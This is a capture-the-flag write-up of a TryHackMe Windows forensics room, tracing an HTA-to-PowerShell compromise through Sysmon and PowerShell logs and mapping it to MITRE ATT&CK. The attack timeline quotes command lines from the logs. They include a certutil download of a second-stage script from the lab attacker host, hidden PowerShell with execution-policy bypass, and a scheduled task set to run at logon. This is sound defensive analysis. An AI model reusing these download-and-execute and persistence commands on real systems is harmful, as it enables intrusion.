# 🕵️ Handbook for the Recently Compromised

**Platform:** TryHackMe | **Difficulty:** Easy | **Category:** Windows Forensics / Log Analysis

🔗 [Room link](https://tryhackme.com/room/handbookfortherecentlycompromised)

## 📖 Scenario
A Windows workstation (`THM-JCOLLINS`) was flagged for unusual activity. Using the collected Windows event logs, the goal is to trace the suspicious sequence of actions and rebuild how the machine was compromised.

## 🧰 Evidence & Tools
| Evidence | Content |
| :--- | :--- |
| `Microsoft-Windows-Sysmon%4Operational.evtx` | Process creation, command lines, parent/child relationships |
| `PowerShell-Operational.evtx` | PowerShell script block logging (Event ID 4104) |

**Tools:** `evtx_dump` (EVTX → XML), `grep`, `sed`, `base64`

## 🔎 Methodology
1. Converted both logs to text so they could be searched with standard CLI tools:
   ```bash
   evtx_dump "Microsoft-Windows-Sysmon%4Operational.evtx" > ~/sysmon.txt
   evtx_dump "PowerShell-Operational.evtx" > ~/ps.txt
   ```
2. Filtered out the noise (hundreds of normal `msedge.exe` events) and searched for suspicious indicators:
   ```bash
   grep -n -E "mshta|certu|schtasks" ~/sysmon.txt
   ```
3. Rebuilt the **process tree** by comparing `CommandLine` and `ParentCommandLine` in each Sysmon Event ID 1, instead of relying only on the order of events.
4. Read the full multi-line script in the PowerShell log (`sed -n 'X,Yp'`), since a `grep` on `ScriptBlockText` only shows the first line.
5. Rebuilt the obfuscated strings (concatenated pieces) and decoded the Base64 blob:
   ```bash
   echo "<assembled_blob>" | base64 -d
   ```

## ⏱️ Attack Timeline
```
Explorer.EXE (user double-click)
 └─ mshta.exe pipeline-check.hta                (user: j.collins, Downloads folder)
     └─ powershell.exe -nop -w hidden -c "..."   (hidden window, wildcard certu*.exe)
         ├─ certutil.exe -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1
         └─ powershell.exe -ep bypass -f pipeline-sync.ps1
             └─ schtasks.exe /create /tn StudioPipelineSync ... /sc onlogon
```

| Step | Observation |
| :--- | :--- |
| Initial access | User opened a malicious `.hta` file from `Downloads` |
| Execution | `mshta.exe` spawned a hidden PowerShell |
| Defense evasion | Utility name hidden with a wildcard (`certu*.exe`) |
| Second stage | `certutil` downloaded `pipeline-sync.ps1` from the attacker's server |
| Obfuscation | URL, task name and paths split into concatenated strings |
| Beaconing | `Invoke-WebRequest` to `/checkin` (returned HTTP 404) |
| Persistence | Scheduled task `StudioPipelineSync`, run at logon with highest privileges |
| Staging | Script wrote a hidden `.sync-cache` file in `%TEMP%\PipelineSync` |
| Log export | `wevtutil epl` exported Sysmon logs to `C:\c2serve\` |

## 🎯 MITRE ATT&CK Mapping
| Technique | ID | Evidence |
| :--- | :--- | :--- |
| User Execution: Malicious File | T1204.002 | User opened `pipeline-check.hta` |
| System Binary Proxy Execution: Mshta | T1218.005 | `mshta.exe` executed the `.hta` |
| Command and Scripting Interpreter: PowerShell | T1059.001 | Hidden PowerShell with `-nop -w hidden -ep bypass` |
| Ingress Tool Transfer | T1105 | `certutil -urlcache -f` downloaded the second stage |
| Obfuscated Files or Information | T1027 | Wildcard and string concatenation |
| Scheduled Task/Job: Scheduled Task | T1053.005 | `schtasks /create ... /sc onlogon` |

## 🚩 Indicators of Compromise
- File: `pipeline-check.hta`, `pipeline-sync.ps1`, `.sync-cache`
- Host/URL: `pipeline-cdn.thm:8088`
- Scheduled task: `StudioPipelineSync`
- Folders: `%TEMP%\PipelineSync`, `%APPDATA%\PipelineSync`, `C:\c2serve\`

## 🚩 Flag
`THM{...}` *(redacted)*

## 💡 Lessons Learned
- Follow the **parent → child** chain with `ParentCommandLine` instead of trusting the order of events.
- A trusted binary (`mshta`, `certutil`) used in an unusual way is a strong signal.
- Obfuscated strings (`'htt'+'p://'...`) often hide the key information, so rebuild them.
- Always read the **full** script block, not just the first line of a `grep` result.
- On MITRE rooms, give the full sub-technique ID (`T1053.005`, not `T1053`).
